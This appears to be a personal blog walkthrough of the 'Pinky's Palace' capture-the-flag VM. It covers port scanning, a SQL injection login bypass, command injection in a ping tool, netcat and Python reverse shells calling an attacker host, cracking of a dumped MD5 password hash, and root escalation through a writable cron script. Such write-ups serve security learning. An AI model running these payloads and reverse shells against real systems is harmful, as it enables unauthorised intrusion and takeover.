---
title: "Pinkys Palace Walk through!"
date: 2019-06-01
categories: 
  - "ctf"
tags: 
  - "bash"
  - "cli"
  - "ethernet"
  - "geek"
  - "hacking"
  - "kali"
  - "kernel"
  - "linux"
  - "sniffing"
  - "terminal"
  - "virtual-box"
  - "virtual-machine"
  - "vulnerability"
cover:
  image: "images/lincom.png"
---

[Pinkys Palace](https://pinkysplanet.net/pinkys-palace-easy/) is an Easy boot-to-root type CTF which touches various important topics and personally it has been a wakeup call for me that's why the blog post.  I have been doing CTF's (Boot-to-root one's mainly) for about a year now, and as with anything else i have tried to do more and more difficult one's, that don't have obvious security holes which at least in my case (and I am to blame) took me away from the basics, How? You'll find out soon. I found this CTF VM today in the morning and started poking around.

1. The VM is kind enough to list its ip address else this would have helped.
    
    ```
    netdiscover -i wlan0 -r ip/cidr
    ```
    
2. As [ippsec](https://www.google.co.in/url?sa=t&rct=j&q=&esrc=s&source=web&cd=1&cad=rja&uact=8&ved=2ahUKEwjq4-nOxMjiAhWVfCsKHeDFBKgQFjAAegQIARAB&url=https%3A%2F%2Fwww.youtube.com%2Fchannel%2FUCa6eh7gCkpPo5XXUDfygQQA&usg=AOvVaw2OFYnWcpgcSLY8Mm5KD_s-) does, A thorough nmap scan shows we have port 22 & 80 open on the VM.
    
    ```
    nmap -sC -sV -p- -oA v0pinky ipaddr
    ```
    
3. port 22 is running SSH protocol 2 and a patched version so no heartbleed.
4. We move to port 80, which in browser shows a site under construction kind of message.
5. Looking for comments in the site source gives nothing.
6. Then a directory scan using this gives following directories... /dev, /uploads, /css and /portal\_login
    
    ```
     gobuster -u hhtp://ipaddr/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
    ```
    
7. Looked into the first 3 found nothing but the last one presents a login portal as the name suggests.
8. Again, I looked around in the page source and found nothing.
9. It's time to try some default username/password pairs, which one's you try depends on what comes to your mind. I know these are there in most wordlists but i do this for some quick and easy wins.
    
    ```
    admin/admin, admin/password, admin/12345678, admin/1234, root/toor, root/password etc.
    ```
    
10. Now onto SQLi... This is the part which baffled me.. After trying the default passwords I immediately resorted to hydra without thinking about SQLi and hydra being hydra gave me 16 possible passwords none of which worked. It never crossed my mind that the login would be exploitable by something as easy as a basic SQLi. After a failed attempt at hydra I started pondering again and then it came to me. Immediately within 3-4 tries in burpsuite repeater using this input I was able to bypass the login screen.
     
     ```
     username: pinky' OR '1' = '1' -- - along with password as password
     ```
     
11. I copied the url from burpsuite and entered it in the browser and found an extremely vulnerable ping application based on the use of system's ping command. Whenever I see something like this Command Injection comes to my mind and here it was extremely easy, using a ";" followed by intended command I could navigate through the system and even initiate reverse shells.
12. I decided to initiate a reverse shell as the system had nc binary. I wanted to
     
     ```
     nc -e /bin/sh attackerip attackerport
     ```
     
     but it did'nt work, I tried a bind shell
     
     ```
      nc -nvlp porttobind -e /bin/sh
     ```
     
     that too failed so I hopped onto [pentest monkey](http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet), looked up their reverse shell cheat sheet and found exactly what I was looking for..
     
     ```
     rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f
     ```
     
     This one worked like a charm landing a reverse shell on my machine as www-data.
13. Next I looked around the system to know more about it.. kernel, users etc and finally checked in the portal\_login directory under html. There reading login.php gave me mysql DB credentials.
     
     ```
     cat /var/www/html/portal_login/login.php
     	$DB_USER = "pinkys_dbu";
     	$DB_PASS = "pinkysDBp@55";
     	$DB_HOST = "localhost";
     	$DB_NAME = "pinkdash_db";
     ```
     
     Looking at the password it was clear brute forcing it would have been a poor decision.
14. Using a few mysql commands I was able to acquire an MD5 hash of pinky's main account password.
     
     ```
     mysql -u pinkys_dbu -p
     {Enter $DB_PASS Here}
     show databases;	
     use pinkdash_db;
     show tables;
     select * from users;
     pinky 65f7886a4b9fc1214e3c365222321f93
     ```
     
     I opened a tab and submitted the hash to [crackstation](https://crackstation.net/), They found the corresponding password to be "!!pinkbabygurl!!" .
15. From there i SSHed into pinky's account and it worked.
16. Now for privilege escalation I chose [LinEnum](https://github.com/rebootuser/LinEnum) script, downloaded it on the target using wget and fired it up.
     
     ```
     ssh pinky@targetip
     wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
     ```
     
     It fills the screen with soo much data and every bit is important.
17. Going through the output of LinEnum. sh I came across an empty python file owned by root but world writable! Looking around I found that a cron job executed that file as root regularly. I immediately copied the python reverse shell code off the pentest monkey and edited it so as to form a script file out of it. which looked like this.
     
     ```
     import socket
     import subprocess
     import os
     s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
     s.connect(("attackerip",attackerport))
     os.dup2(s.fileno(),0)
     os.dup2(s.fileno(),1)
     os.dup2(s.fileno(),2)
     p=subprocess.call(["/bin/bash","-i"])
     ```
     
     Then put it in the python file, saved it, started a listener on my machine and then waited.... In a minute I guess I had a reverse root shell on my machine. Got the root flag, changed the root passwd for lolz and deleted the VM!
